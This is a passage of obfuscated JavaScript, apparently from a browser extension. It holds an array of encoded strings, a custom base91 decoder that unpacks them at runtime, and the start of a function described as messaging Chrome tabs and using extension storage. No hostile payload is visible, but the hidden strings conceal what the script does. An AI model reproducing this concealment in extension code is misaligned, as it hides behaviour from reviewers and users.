  "E#ogom9;Vr@13bQP}V4Jomu",
  "E#og_!MUPUD#)P+q|ltNLN@Z:",
  ")A<[m.a!C",
  "{5LvJjTOug",
  "BGHjI",
  "q,@4$?gm",
  "#HMY",
  "4.VYsJM4`",
  "|sF^klR2",
  'Zh[%a9ES_"egJCc',
  "@PbVH|3@A",
  "F^u[a?aBNOn/eG",
  "}C.BN|k!jT7/mN",
  ',V&WWh"m',
  "F^]ND|Ab.T<",
  "CItRqFrE(f",
  "IW~$]",
  "K:`J;oDg",
  "[:yX",
  "4)ZX~Gy4c",
  "5~?<r@(T",
  "$6];xVK*bI0iG1N",
  "4HwBq",
  "}b$XZS:~",
  "_b5M",
  "#0?MwU5#r",
  'VwnG9="u',
  '#wtjwUW;h:>,m"!$',
  "F^,QninYjT<",
  "3*[BFR3m",
  "{5UVYjXYjT",
  "][3V",
  "^=YB",
  "cLpi6@%%DE",
  "YF=a[!s`LX@+v",
  "F^I}r?rBTx<",
  "qsVq",
  "eH:dqxF",
  "54:d>",
  "PH2S",
  "~;@S",
  "+Jwq",
  "!!;dG,QB",
  "b@=d",
  "|!tS",
  "qs!&_",
  "j7l6W3H&3}Z",
  '6k"M8URf3}N:I8',
  "n)5j]lqBbVaID=y))?6l45kc",
  "$bqwI?(ND4m2C",
  "Up<om;+!B<T[C",
  "Pp&w;!c:`qvu^*>koC",
  "Yp8W@v[i672hAnQ",
  "ne{gn&GlB",
  "kpIjq6@",
  "lRAQ",
  "Gpljs",
  "]7()w0QNH",
  "ne[f_$nK",
  "Yplj9I>l`qi{:Y$Ide1B*[wC",
  "Yp8W@vf|D7FL>b",
  "H9[i0=5C",
  "Yplj9I>l`qi{:Yttymt{g=@",
  "wS()PgINaD",
  'zm8Wt7~"mJgW@9!sgr:5&nON:DsQ>b',
  "lRAQR){xUq",
  "X>&wb]5!HcE|Ca2`",
  "/.ljC]F:5T0",
  "1B~r1})/S",
  "x>y`X*l",
  "/,;o",
  'Hp}A$]".?Ov|udes',
  "/,;o,8~NcX",
  "Bg/I>",
  "s*iVn%P",
  "sE]Sn~_pJ",
  "e/Z|p",
  "xZonqXnOpFsr#/",
  "rNs)T",
  "W7>3$mRzU+ah=!.Qi_KS/!8:iDE",
  "ZZ[)}8A",
  "xZHjZ3y#lt",
  "aBg?[W;z=OU%P9^f",
  "jv]&",
  "gL>xvb~S+SHL%$qgNgP+SoalsSF`o;+3ip4(",
  "fu]B|$fT",
  "r*4I)qn^H",
  "c/*#f~RKJ",
  "b7~#jbF9h^0!{v4,KC)dGWGcI_!",
  "3bOlvnqN^/dQ[^=i2[gW^_KlY",
  "YYaZl9(N,J_|?*yW2P{gO9@",
  '3baZl9(N40c_19".y0PjZ?ul<0t49UQEZDb',
  'Hprf"mo5aD[W.RHsX.()(e>)"X8FC',
  ")dW|+X)/",
  "@Me$1fbL5]:+^fcKp]xY$?N1@q=!ZetJ*zE|",
  "wS(),JB|_=Bqp$}IwS;BYvlNVh@l>b",
  "dRAQ",
  "m.|%q6uNB",
  "AA_]%oxwKYq`<;d)~7ZEUo&",
  "dR&w;!kX>T",
  "lR<ofvzN^c",
  "ZR[OK]H+|cS&C",
  "wS()/8h!E=fq$:0LUPfB",
  ',4"0M/,C',
  ".&<o!)7562_;@",
  "Mb;Ba9Hx8dLQC",
  "fk$OWk6D[oX&C",
  "lR&wa!F:B",
  "GUqwW",
  "ZpsgL",
  ":mFZw~>K",
  "8s]>nq~Lb{9.$",
  "@i.p24NSJ#3&A",
  "/_6T,_bB|>1sA",
  "/Kyb,",
  "tgUefV$",
  "ta|TfsDdp",
  "`y]>@Y>l,G_9SK",
  "94_TE",
  'KPMqig((a"vm$i',
  "wLK@_",
  "uR|/96uW",
  "[g*b34flm",
  "lR&w;!kX>Tf=F0S",
  "3bOlvnqN!aPF1,^s(S@B",
  "3bOlvnqN^/yi4GONZgrf$mpFY",
  "YYaZl9(N~DHg:Y",
  "fY7f",
  "3baZl9(N40a5hE7k4gwKm&af3Hy8?*QEZDOs7w+hD2K/YLTM/.6%/)nK",
  "3bOlvnqN^/yi4GONZgK",
  "3baZl9(N40a5hE7k4gwK8&(NB<T[/D5E}HF6,5,X_<j4(9lPNC",
  '0bHFC>"i!//Y;7ONWg#{U7@',
  "iX8i",
  "wj6a~",
  'F"jt~w}HD',
  "ZG=s}Kn",
  "=7cs%/n",
  "1S?1^a=gy7BYzX6R&;$x+",
  "nEwN=aWg!",
  "B?T9;#c",
  "QOE9{B,/$",
  "j>t6L9PcF",
  "&[|wp;@",
  "T.~Oq6)N3HH,iY4s&@",
  "It_{(|jX@>QX<7sih18|/%jX;DM",
  "S>7O7wocW4]^!Y",
  "&Bl|}?g;B",
  "wCE5_#L",
  "Z`pC;I>GhZr[?<AVQj,S,5*0*Oa.B.});jFE*r~C1D+<i,,o3W]NQga#hZ^Vp}XN<W]N|Q5nrOb.<J,)",
  '[T}5Mqnps|9!&^!RCj,S1#a0K:2l"}})~[|=',
  "eBx[4IV8Te6RoYhL_g7O7wNKM4On/DCN/s<oc,4i6JCVa7LiT._{g=qlpSKVRSnL(GM6T:,x5T",
  "#id6O*G",
  "4~L6);$Zcqq5jmTV#G",
  "ItM6,5F:ad@n~EFPsR>w)IhXEX@nX]X",
  "}S()l7>)h7lbv^o",
  "ppA)y~pX#JN]xY",
  "iR;o,&WlB",
  '*tAQf#(zAQJu)$hSCumQ_OL"b',
  "cpab",
  "GU<o",
  "Ip[Ou]F:hTg",
  "wS()/8r;Y",
  "+bXQ",
  "WiC[J(FC",
  "1}/w1XtcK",
  "_Q@kud[",
  "9#GO",
  "tjuEs",
  "B1cS",
  "B1)0X",
  "kg_{FnskVJjTp$ltT.K",
  ">n7zr=5]Rr>^1<hS",
  "8,rdJ^]jgkx",
  "11#Tx{VQ]",
  "a1;6",
  '"`_zZ{"v',
  "An[n>/U+hF}#1xLb}3)_U",
  "kg_{l7>)h7lbv^o",
  '""ZP6?"NV1l8gH',
  "TXG{S,o<m",
  "IKZ@OV20Z@1!P/jxQ!&@rc]yk",
  'z")k',
  "AY?Ob(VuCbAaXxM4",
  "J.bFTau#Us|",
  "+X1{o",
  "+X1{!iuLm",
  "J.`{",
  "<XZ@",
  ";RfOr/;W",
  "wYvYA8zKFs@,2K[v$E",
  "dR&wM;$;>2$3zPIr8Db",
  "$bHQu%Tcpq",
  'q[1}")?',
  "ZAN8<",
  ">NDX52Xi<u3;LA",
  "ZA^Z",
  ";#3`o",
  'O")>@;gx6+@BnWox',
  "EtV)YvlNV7$I):$LCRAF(m+C",
  "fYR6W",
  "lR<oMgocW4k_xY",
  "_9kOs",
  "([no",
  "0bAF@v%i;DsQd*zW#S@B",
  "$bHQs",
  "$bHQonuNX2`2BH",
  "QHqQ",
  "Dd4Q<8Do",
  "FAIE|MCC[c@a0Um>Dd5~v|@o",
  ")S~H0[wi!/`AN7f",
  "Upljs",
  ")SvfX)0l<07u/>khiRIjh)ul7T",
  "kpfo",
  '*bt6u]$z=qI[[K"i4t|%e^8l7Tp3cEg.!q~f/:>K6Ti',
  "(3lfH%F",
  "73lfH%o2Man3cmw6JcTdA,AqaDJ=F",
  "a?{dU%sq<uQlr$ae)cNf,Xw@Joa3c",
  "73lfH%*a&an3@8Y7R}e&Zxu,$oJ=F",
  "4HkWL_CB+bk[c",
  '6rkWL_CBJOjC1kX";*$m;~Es(Ev/eG',
  'OIX}r{q<v[/.;|T7W;2=T;wP)$s"bq$i&vV1i7T(.YA"{KK4',
  "_]X};pEf",
  "08b0X",
  "R],[+L7R0",
  "<^Yk;L2_G0)#Eq9",
  '0B#ko!u08mA"&l6O^8Yk',
  "D8616",
  "tI,;sQJgFwT",
  "1]W;mh9[VYW,F",
  "L`2=?",
  "&%u%?",
  "tI,[nJtf",
  "zlPFEazD",
  "/lUH?h2hxV",
  "oJ`jdg9Dp{8:,viQj*(b:8A",
  "RJ!6`",
  "JW>QOuj",
  ">,gQ8#j",
  'KW`a"hJ*)$V,,f+_{,u%!VT6OR$)&l7~9I(gS',
  "WI=`x2!N}H$>veEU`foL>$u",
  "Ap,4;*u",
  "=s14wA#xL",
  ";*~V",
  "6rkWL_CBJOjC1krluC>i{7McQTz/]8z9}P!v4`Em",
  "e*JdT?z0{BfiWGP9kW]=PWxMng7X}zg^U{+4^9PAib2X?((te2]=r|~/Q",
  "l5eOV&ph",
  "C36Ce",
  "!5sobRJ!C",
  "+$[YVRnlZCrcp1N",
  "CScYf0;C3<q@|WxI$3[Y",
  "/3x{x",
  "D=sVL]wvKXa",
  "{5BV<?NoH[BsK",
  "T=cY",
  "RinyP",
  "|%;%P",
  "D=so*wDh",
  "N=UCCW3f`per$`N",
  "D=;%D_(xk",
  "a4cLRd.",
  "5+S]",
  "L+)q,}o{cF)1P",
  "?ORC@W(j",
  "?ORCMBp**u",
  "&47]",
  "nI1{tXnj",
  "oIY99U4$G(S=%GaHpb*{zVYrkFL,]YjKGb`LtN.",
  '9MWVu70l["sbDB',
  "wB_]I;#",
  "_sv]3c#",
  "`Bi7@?w2ruHsshbl)s;%0H@xF<h%y48QNK^kg|/K",
  "Bsy]C067O6~Hx0QOZYp8u>=C",
  "RkNdX=TO5g",
  "3*:v3#s@A",
  "95+4gj1",
  "@HJd",
  "<kNd`+c={g7K}z]^:=j$?MVOqgd.i(xu",
  "}P]=e01",
  "}5[We#T%A",
  "EjwZRzZXe>=V$H",
  "V:=cC",
  "kMdqA&etWQK+9MOJpNUKn",
  "*MsS<TnX4g",
  "xka>@`]YbNv/l(Ae!H$m,#]YAbT[c",
  "EHJd",
  "neqW2$N!*L<",
  "1GDd:P7M3E)c/S{o5*k",
  "GGa>@`]YSCNv?G",
  "~~[Bc;viTg=RQ~",
  "DM).){3`yaKX|~",
  "pMb?x<Hc0a^mHp0O",
  "#M8@t;f`_p!n1",
  "cp/?",
  "+HThI",
  "t,e^z+T2",
  "11|}UVC@oa*k+1",
  "FX=h=^Z8wL/;31",
  ",XWEQz(U:Ly%(,:N",
  "lXt6]Vp82,$d.",
  "U,_E",
  "/pdfNv72",
  ")qsZ3{=r6dDPx",
  "A~P#|V*g`>]E.",
  "SQ!hwQ6a&ZWq.",
  "SKe4xF:*G",
  "k5OW`+P@pg&X_H]^dc1.d",
  'z!Ddo$yYL<(K|"+l1GNdQS7M7L<',
  "T^SWgj|YxNL~lz9p(^@4z]1",
  "T^SWgj|Yb<7Xh(Qe{P[BH|O?xNL~lzC",
  '6(0r|g"F:jXp<Q?H3IVex"ycTdq[tJo',
  "T^SWgj|Yb<vIW7#OFpSBW`2YjT<",
  "yt+(~>1",
  "z^@4c_Q?.T<",
  "#[/$5~1",
  '(k8jX_Ryng+[[mL!Vx[BD|EmtLW3zCcYJT:v|+eOpLv/F"Xs;*k',
  "T^SWgj|YxNN%}GL!i68SJ^:=#=4`6~{g2XdN",
  'bV[WI`qOlx#:xru"6T_vwjnYQ',
  "@HbV7ntD$28LANatXv0|l7&Mj2?i(PD",
  'jl@Fj3mB3E8DF"]l}H]=a?2y5L*',
  "1GDd$3MDvO*",
  "s[/$5~B^.T`:D_>sUU/=Nob1",
  "YHP$3#s@A",
  "&k7Bo$yYbNzXz_I9",
  "3*/=??So%ERUc",
  "e*JdVot0m",
  "e*JdT?z0{B",
  "@#a@Y^pc",
  "N5h%4`.Q5T2/eGtt@*aVhhRy.LO[u(C",
  "Ae?Wo~H==OF",
  "h+pd(#]YpTbXdz<r",
  "h+m$]M7M!Q",
  "T^SWgj|Yb<`!WkS9h[>i0Mn@.T4_WS0^",
  ",V&W!Sgm",
  "s[/$5~@A5TInoa]^(^BVz?9DYda",
  "*{bV4hKOQ",
  "*{bV4h8=*T",
  "}5+4E?XYA",
  '}A"Y.i6Fhb8:#r:XK/g%qYhz>J!c(',
  "!xbvd1f!{",
  "(@*mYf,*hHL",
  "DdxYf;}!{",
  "@HbVtvVOIL9FoG",
  "F`9W!",
  "%[BA0K0}#a;J9RI}l[vIGFj,0Du",
  "jl@Fj3mB3Ev",
  "pGAFq",
  "0u}d*i5Z=O7K}({o8cs4%#.M{g}",
  'Rk~VFRn@EPI_Cqd"l*[=Y',
  "}5[W%#<m",
  "U^BV",
  "}P[BD|T=Q",
  "wr}Q_F0}MzPEpr.{S1",
  "yZ`Cq|2ys",
  "[W1G]2}1;(B",
  '"SX]!@[',
  "+U@Ch{My`+z%Qz*9lB]H",
  "Rgs3^=.jjG",
  "mSX]!@)gwg}%ZJ7T{#Y>8}My_g3vP/8FZA[",
  'jqZ]2"mys',
  'n!Y>8}My_g3vP/8FhwSpE"xw]t)X1vzaCb',
  "yq`C,MO1]t4esn<O.;8|Q,u}=t?>EZ1",
  "3qUPevfp^`USb",
  "!!6%NhyjfedeEW",
  '&q@CL"cys',
  "1|Si4",
  '`CSPcNJ(Q~"%~o*9Agv;6=Mj7',
  'kB>3yNUd1tG":n',
  "lF3=lz|jYD",
  "Ll#]d",
  "WW<YyN0jvz<_w9,ae;ap",
  "J!:h4=spZtB",
  "J!:h4=sp,g",
  "0S2C",
  "FiUPM]d__g",
  "7W/PAl2H",
  "zYhQ%$Izt",
  "|:TMnIiTl)>",
  "ec=nF3]<6<9WpZ7VhQcNg.()D;v4cL:",
  "A%YnIvezt",
  '(k8jX_Ryng+[[mF8o^g$~?=TjT+[a9wl}H]=a?2yug5x",z98HVv3#k=*T$*ANX";*>i4`<m',
  "Sk&WNoo.C2F/c",
  '(k8jX_Ryng+[[mL!Vx[BD|Em8LZiLP|"i8_V.+.Q5L(K+{j{JT:vwjnYQ',
  'e*JdT?z0{BfiWGP9kW]=PWxMng7X}zg^U{+4^9PAib2X|"g^aHg$o:yYQ',
  "Q5}QJ",
  "OH[BI`9OQ",
  "0ubVW`]Y6Qn~EzC",
  "Q,~VD|:Q5L2XUS@eu5bV",
  "!5@4@",
  "3*[W7$R/cxP",
  "bV[WI`qOlx#:c",
  "Uv:vq",
  "WV[WI`qOlx#:a9z95*k",
  "(k8jX_Ryng+[[mPY9{kWFiO8vOS`w`I9:=#=4`6~{g2XdNj^gcR}JjFopL.x[m",
  "}^ov>h9?b<~i_SJ^",
  "Rk#$e:1",
  "(k8jX_Ryng+[[mIY?[:v|+P@eOgnUS9pbV[WI`qOlx#:t,TtUURB@`%DD2aR1",
  '(k8jX_Ryng+[[mF8o^g$~?=TjT+["cAe!cwkz?&Mj2?i(P|!Vc`v|+c="b*/eG;^BG&WE?4[{g~bR(ep@HJd',
  "4HkWL_CBJO(X>acsvV[BH|O?{g",
  "55xI2]XYA",
  "N5XN",
  "HPAF4`qO4J",
  "9v1A",
  "rP7W7$VOIL_iMG",
  'HPDd9h3@pLzx3Hp"',
  "@eA4+j5Z=O7KtqTtU{@4Fi1",
  "4P8jq`eOmH%2c",
  "qg%UR{)G",
  "tb*s!SZ",
  "tPB]O",
  "/J|v",
  "5P2<i6$X8*2mI",
  "+2Dvs7>MWJ!JuD",
  "5gyxR{|QGPnJI",
  "1g0<0NsQOi6?j~",
  "PgWvKT7cCi#h7PCp",
  "d|R<JND_%iY",
  "PguA5{RQ5`",
  '|%`vw}#4qX/?<~gK2<o]g<hjd"0>k#"(3q85(Kgu?*J>rP4(',
  "MP`v<T.G",
  "FbkF`",
  "QPmXO{KQF",
  "4!*s<{oMEFdl.#$",
  "F)lsWVSFbiJ>3@c|!b*s",
  "_bc5c",
  "7%m<0N+BIhg",
  "{yo]R",
  "3USUR",
  "T|*UW7CI",
  "7%mXA+7G",
  "v,LeZlNe@q@q<3",
  "c,(n}U=",
  "[K@1wX5M9pQ,,e+>?IKJmxi@Si#*{*y?bQ>/LQMM!3;(e~J7OuASa",
  "C]5b@Px9tw4KRg(]",
  "+2&N|SZ",
  "&mBNblZ",
  ':2yx>6+;d"8mmGOM}mSUV8gc|Q"d3@KC+2Dv{8;;hD=)CpgK!$$D',
  "BG7B",
  "RkNd!",
  "}H~V%#I@A",
  "(8JdBZ]yJdUX|RprcXKdFWq0k",
  "O5ak",
  "55J|6S5DZUY_oG",
  "RkNdtvyY.T",
  "s{g$I",
  "G{~A",
  "8Hg$h?{m",
  "4P8jq`eOQ",
  "s{g$}:Q=;2<",
  '&vSBg`ZQng&:Hr."',
  "4HUVI",
  "4HUVX,Q?A",
  "HH,4<R~YQ",
  "EHg$PP?c",
  "{P*vq`,m",
  "s5bVu:1",
  "sH/=I",
  "f2ed",
  "(k8jX_Ryng+[[mPY9{kWFiO8vOkFw`P9AG&W`+:Qdg[K6{TtEcLW0jumY2!Lc",
  '=kYV@`EmtLUK_P|"#[[BW`=TpTY[0#g^_e$mW`smbNOn$G',
  '(k8jX_Ryng+[[mPY9{kWFiO8vOkFw`P9AG&W`+:Qdg[K6{TtEcI4c_Y@AO7K[H."',
  '=kYV@`EmtLUK_P|"#[[BW`=TpTY[0#g^_e$mI`ZQng&:]8NeOc',
  "(k8jX_Ryng+[[m5qgcC47$3mQTA%n(8ljlSB",
  'N5h%d|qOL<;j3Hp"xAkW!',
  "*#+F3#1",
  "EHbV",
  "m9`jq`1",
  "EHg$s#c!A",
  "EHg$q%1",
  "EHOW>v1",
  "EHOWj21",
  "!,kWZ?1",
  "cG~V",
  "~lI$5~1",
  "AGbV4hsm",
  ">5!vq",
  "EHLvKRsm",
  "s0#{O^`.N",
  "}HSWo~P@A",
  "EH+F5R?MXPw,mN",
  '@HbVy*$QngRUw`0^vV[BH|O?K75M"z/^!c',
  'EH#$:?xDjT2I7"P9Pvk',
  "EHJdg`J=;2OD>_Ht",
  '95g$X=AsjT2I7"P9Oc',
  "}HA4R?]/9O2/(_YlTc",
  "K^8j*igmp2<2Daq9",
  "&v]=z$!..T",
  "GGP$1]xDPT",
  "i8:v??I/.LT[5RieK^k",
  "HHSWSMh/9OzXc",
  "XK):kP}MG",
  'r["4<R[%.T#:9"+l4Hk',
  "Sk&WY",
  "4H=d}",
  "GG/$4`1",
  '=kYV@`EmtLUKaag^@Hh%4`Y@5gU/h(QeRk&WWh"mQL{_bS."@HCN',
  "T^SWgj|YxNCq1`Wp}HDdlhqOjT}",
  "T^SWgj|YxNz/ANTtPvSB.`xD8bz:2*Ip%{P$r|:oxNw,>a9p^{SB*i!c",
  "HH8j*igmp2<2Daq9",
  "=kYV@`EmtLUKPPyl5CSBY~VO`bIL@z9pGGzd>hnYA",
  "95Fj=R<m",
  "95+4$?byeO",
  "}HG$%#Em",
  "3*:v4`+y?x8LAN",
  'wrA4R?"@eOInUH]^W5bVY~$QPL{_dNS99{kWFi!c',
  "}HDdlhqOjT",
  "s[/$5~)p$2D#e_=^8|c",
  "3*[BFRk!|T::c",
  "S[i4q",
  "s0dBz]$:N",
  "s^|k",
  "cG#$e:1",
  "iZ|B&Ly1",
  "4HDd}",
  "gP24u:1",
  '6j,G"e@|Ja(StnHWYCB>K@1',
  "B*.<x$ByG",
  "*#9Wu~VO:d",
  "PK[Bu:&0m",
  "(8#`bl*[9aFM1GqTCR*kV",
  '(8eGYI62h="~V(VEc,5{<L"#dQ8"5nVg_Zk_1lp}sz?*=c',
  "(8#`bl*[9aFM1GqTCR*k!9A,.=.iJD`W|vcB`4I|YQyU)9bT.iTBOs1m)/QoADLC",
  '(8eGYI62h="~V(VEc,5{<L"#dQ8"5nVg_Zk_1lp}sz?*1',
  "*#tjY",
  '(8eGYI62h="~V(VEc,5{<L"#dQ8"5nVg_Zk_1lp}sz?*%9WT.iTBVl*Q)/VoLaAWW3S{B}_1',
  ":Z@jEs58c+E",
  "(k8jX_Ryng+[[mPY9{kWFiO8vOkFw`P9AG&W`+:Qdg[K%S)l.lkW2W1",
  '=kYV@`EmtLUK_P|"#[[BW`=TpTY[t,atRk3Vs0cc',
  '(k8jX_Ryng+[[mIY?[:v|+s@"b~i{(QeRg>i;#c!Yd',
  "95BV",
  "c5!v:+#EbNKXmN0};C[BW`3m!pL:dNv^juDGzW3@4=!dC7y^X88VR?5DQ",
  "(8m=Go0xJQ=U%`%gw4*3{Ii~YF6PIYDro4UkV",
  "(8m=Go0xJQ=U%`*+w4UkIIi~YF6PIYDrYC}{t!1",
  "(8m=Go0xJQ=UN(8Hbpc",
  "bV240jgm",
  "e*JdI",
  "45Dd}",
  "t5Nd}",
  "2L)/j2{m",
  "3*[W7$Ym",
  "T^SWgj|YxNw,>a9p+HzdhhRy.LO[u(9p.t_V.+T=`b[KA<+^(^v4d",
  "T^SWgj|YxNw,>a9p+HzdhhRy.LO[u(9p,rUV??Pm+gwiD_>so1",
  'fr[W,#c=3Xz:sS.""rAFlh,mw20it,+lBG>iV',
  "/:.m",
  "lHP=8`U@$2i:c",
  "F^8IR?(D.2H.Cqz9Vc",
  "FvQ/lh!=Q",
  "DPJde%n@P28L>a8lnvk",
  "][G$I",
  "5k3Vd&.DQbj)1",
  "%v2F]Mw#vbmzD_>s",
  "@HJdH|:o{g",
  "(^8j&_N=5LF",
  "8HSWJjK9hUILUqTtTc",
  "{5bVK~)MAbT[x{2u+5Jd}`Ry|T::w`=^W5g$I",
  'Z[_Vt0*}5LEn%"r',
  "s5@4!",
  "^{B>FiwEjT=j){v^",
  "@PkWr?1",
  "={g$JjgmdLlZ@N",
  "e`9WD?Gi%xi:c",
  '"lI$;#D?k',
  "dGkWW`1",
  "bV_V4`1",
  "}Hv4!j9DQ",
  "^#bVM|7.j2F~1",
  "tk~Aa`No,Eqdc",
  "B9RWI9jC[VD#c",
  '(k8jX_Ryng+[[mL!Vx[BD|EmLO&X(a"pHH&Wd|8OHB',
  "*3vQiFWm",
  "t3Y>vx+nvb<9c",
  "FvM<;~i/Q",
  "^{3VW`,m",
  "EHOWo~nY$2`,k<C",
  "s{bV",
  'nl"4D?gm`T#:){ep@*$m@`cO5g{Xdz9pdGkWUi)p~Ct',
  "F^]N,#:o.T<",
  "!H,Fo#,@jT",
  "GGa>@`]Y%UF/h(6I2e:vW`1",
  "$r]|@72CMz`!Wk",
  "%*R.$<70N",
  "xA&B",
  '?kZGUl^C1EM=lD~lTH[BFliAaVR<LPJ9CH^(q9lC,B1_*Dal?iYq|"jAVF>3<Dya1E{qZ`Vc;=||!(C',
  ')L"(LsOc',
  "W3]`bs]lbV;~>!78|raA",
  "W3]`bs]lbV;~i{ylHH1V",
  '4ASNL3]^L*ur}3aqN5[}?*@Y1H.WCHi4xA&BI`*o>x77X(5"e59W;~k!7gch(aA5W3]`bs]lbV;~P~N',
  ")kDd",
  "HHkWh?gm",
  ",`(Wu~2m",
  "_vYvg24DQ",
  '8wYAiFQQ"np;^7|{yr#|k&Bm',
  'G{bVLM"@;2vK!zZtWHDd.+T=+bT[T~{o!c',
  "AG+4!",
  "*Ao[L+;,T*jHVGR+E{$%4`2@pg7/eG[9?[:v|+k!CTT./q@p",
  "XK^AY~XY7g@Lu(9p3*[BFR3mm",
  "^{bV!",
  "={&W!",
  "(^&B=R@@{g",
  "JHLvD|nA3E",
  "*Ao[L+;,T*jHVGR+E{$%4`2@pg7/eG[9O,&Wj+.Q5L(Ki{+^s`k",
  "juDG",
  "G{s|l%L}jUc;~7!}xleQ",
  "}5@F*i1",
  "*Ao[L+;,T*jHVGIY?[:v|+T%j2mzD_>sfNj$r|<@qLnK+{j{fN!vBo1",
  "G{s|l%L}jUc;4rM!Rr1A",
  "HPAF4`]Y9P!LaS6o",
  "N5~@iF0}Mzic*3!}",
  '<kNd`+I/{g7K<iI9>C>i^#LM4JZO?G>!"*Dd',
  "GGa>@`]Y#*I_~SJ^@c",
  "}^ov>h9?b<`,k<C",
  "v{pWr?aBJOU",
  "e5Kd",
  "Sk&W!",
  "55w:`F@YCL!L(G",
  "RkNdV3XYD2u2AN",
  "neqW2$<m",
  "z^DdC|#YQ",
  "t5~V",
]; // ── function: data: "return this" ──
/*
 * SUMMARY: Runs a block of module logic. Returns computed values.
 */
function callbackFnAlt() {
  var mixedList = [
      function () {
        return globalThis;
      },
      function () {
        return global;
      },
      function () {
        return window;
      },
      function () {
        return new Function("return this")();
      },
    ],
    computedNumberAlt,
    emptyListNext,
    i;
  computedNumberAlt = void 0x0;
  emptyListNext = [];
  try {
    computedNumberAlt = Object;
    emptyListNext.push("".__proto__.constructor.name);
  } catch (caughtError) {}
  IFZYXs: for (i = 0; i < mixedList.length; i++)
    try {
      var j;
      computedNumberAlt = mixedList[i]();
      for (j = 0; j < emptyListNext.length; j++)
        if (typeof computedNumberAlt[emptyListNext[j]] === "undefined") continue IFZYXs;
      return computedNumberAlt;
    } catch (caughtError) {}
  return computedNumberAlt || this;
}
localState = callbackFnAlt() || {};
textDecoder = localState.TextDecoder;
localStateAlt = localState.Uint8Array;
buffer = localState.Buffer;
callArgument = localState.String || String;
callArgumentAlt = localState.Array || Array;
moduleFacadeAlt =
  /*
   * SUMMARY: Runs a block of module logic. Returns computed values.
   */
  (function () {
    /* 128 => high-bit boundary (2^7) */
    var tey7ac = new callArgumentAlt(128),
      callbackFnBackup,
      emptyListNext;
    callbackFnBackup = callArgument.fromCodePoint || callArgument.fromCharCode;
    emptyListNext = [];
    return (
      /*
       * SUMMARY: Runs a block of module logic. Takes one argument (items). Returns computed values.
       */
      function (items) {
        var callArgumentFifth, computedNumberAlt, loopCounterNext, i;
        computedNumberAlt = void 0x0;
        loopCounterNext = items.length;
        emptyListNext.length = 0;
        for (i = 0; i < loopCounterNext;) {
          computedNumberAlt = items[i++];
          /* 239 => numeric constant used in the surrounding arithmetic (computedNumberAlt <= 127 ? callArgumentFifth = computedNumberAlt : computedNumberAlt <= 22) */
          /* 223 => numeric constant used in the surrounding arithmetic (computedNumberAlt <= 127 ? callArgumentFifth = computedNumberAlt : computedNumberAlt <= 22) */
          /* 127 => 7-bit ASCII / sign mask */
          /* 31 => numeric constant used in the surrounding arithmetic (computedNumberAlt <= 127 ? callArgumentFifth = computedNumberAlt : computedNumberAlt <= 22) */
          /* 18 => numeric constant used in the surrounding arithmetic (computedNumberAlt <= 127 ? callArgumentFifth = computedNumberAlt : computedNumberAlt <= 22) */
          /* 12 => bits per base91 digit pair (avg) */
          /* 63 => numeric constant used in the surrounding arithmetic (computedNumberAlt <= 127 ? callArgumentFifth = computedNumberAlt : computedNumberAlt <= 22) */
          computedNumberAlt <= 127
            ? (callArgumentFifth = computedNumberAlt)
            : computedNumberAlt <= 223
              ? (callArgumentFifth = ((computedNumberAlt & 31) << 6) | (items[i++] & 63))
              : computedNumberAlt <= 239
                ? (callArgumentFifth = ((computedNumberAlt & 15) << 12) | ((items[i++] & 63) << 6) | (items[i++] & 63))
                : callArgument.fromCodePoint
                  ? (callArgumentFifth =
                      ((computedNumberAlt & 7) << 18) |
                      ((items[i++] & 63) << 12) |
                      ((items[i++] & 63) << 6) |
                      (items[i++] & 63))
                  : ((callArgumentFifth = 63), (i += 3));
          emptyListNext.push(
            tey7ac[callArgumentFifth] || (tey7ac[callArgumentFifth] = callbackFnBackup(callArgumentFifth)),
          );
        }
        return emptyListNext.join("");
      }
    );
  })(); // ── function: data: "utf-8" ──
/*
 * SUMMARY: Runs a block of module logic. Takes one argument (callArgumentFifth). Returns computed values.
 */
function callbackFnNext(callArgumentFifth) {
  return typeof textDecoder !== "undefined" && textDecoder
    ? new textDecoder().decode(new localStateAlt(callArgumentFifth))
    : typeof buffer !== "undefined" && buffer
      ? buffer.from(callArgumentFifth).toString("utf-8")
      : moduleFacadeAlt(callArgumentFifth);
}
/*
 * SUMMARY: Runs a block of module logic. Takes 3 arguments (callArgumentFifth, arg_2_2, arg_3_2). Returns computed values.
 */
function callbackFnVariant(callArgumentFifth, arg_2_2, arg_3_2) {
  /*
   * SUMMARY: Runs a block of module logic. Takes one argument (callArgumentOther). Returns computed values.
   */
  function callbackFnBackup(callArgumentOther) {
    var base91Alphabet = 'H5OmkhdcE@w^6n]Z%A`Sr*/JFo~T|1xD?BP{="9fNYv&s)qGV;L8plRagUju.Q+:MCKiy<2_>$X340(z,t[!be#W}I7',
      encodedText,
      encodedLength,
      outputBytes,
      callArgumentBackup,
      loopCounterNext,
      lastValue,
      charIndex;
    encodedText = "" + (callArgumentOther || "");
    encodedLength = encodedText.length;
    outputBytes = [];
    callArgumentBackup = 0;
    loopCounterNext = 0;
    lastValue = -1;
    for (charIndex = 0; charIndex < encodedLength; charIndex++) {
      var indexofMap = base91Alphabet.indexOf(encodedText[charIndex]);
      if (indexofMap === -1) continue;
      if (lastValue < 0) {
        lastValue = indexofMap;
      } else {
        lastValue += indexofMap * 91;
        callArgumentBackup |= lastValue << loopCounterNext;
        loopCounterNext += (lastValue & 8191) > 88 ? 13 : 14;
        do {
          outputBytes.push(callArgumentBackup & 255);
          callArgumentBackup >>= 8;
          loopCounterNext -= 8;
        } while (loopCounterNext > 7);
        lastValue = -1;
      }
    }
    if (lastValue > -1) {
      outputBytes.push((callArgumentBackup | (lastValue << loopCounterNext)) & 255);
    }
    return callbackFnNext(outputBytes);
  }
  /*
   * SUMMARY: Runs a block of module logic. Takes one argument (decodeFn). Returns computed values.
   */
  function getDecodedString(decodeFn) {
    if (typeof decodedStringCache[decodeFn] === "undefined") {
      return (decodedStringCache[decodeFn] = callbackFnBackup(stringList[decodeFn]));
    }
    return decodedStringCache[decodeFn];
  }
  switch (callArgumentFifth) {
    case "DmvF2a5":
      return arg_2_2 - arg_3_2;
    case "r72647":
      return arg_2_2 + arg_3_2;
  }
}
function helper() {}
objectOutcome = Object.create(null);
computedNumber = void 0x0; // ── function: chrome.tabs.query, chrome.tabs, chrome.tabs.sendMessage ──
/*
 * SUMMARY: Sends messages to the extension runtime, then reads and writes extension storage and schedules delayed work and produces random values. Takes 6 arguments (callArgumentFifth, arg_2_3, arg_3_3, destructured, callback, arg_5_2). Returns computed values.
 */
function oAanbjn(
  callArgumentFifth,
  arg_2_3,
  arg_3_3,
  callArgumentOther = {
    ["PPx9wy"]: 2,
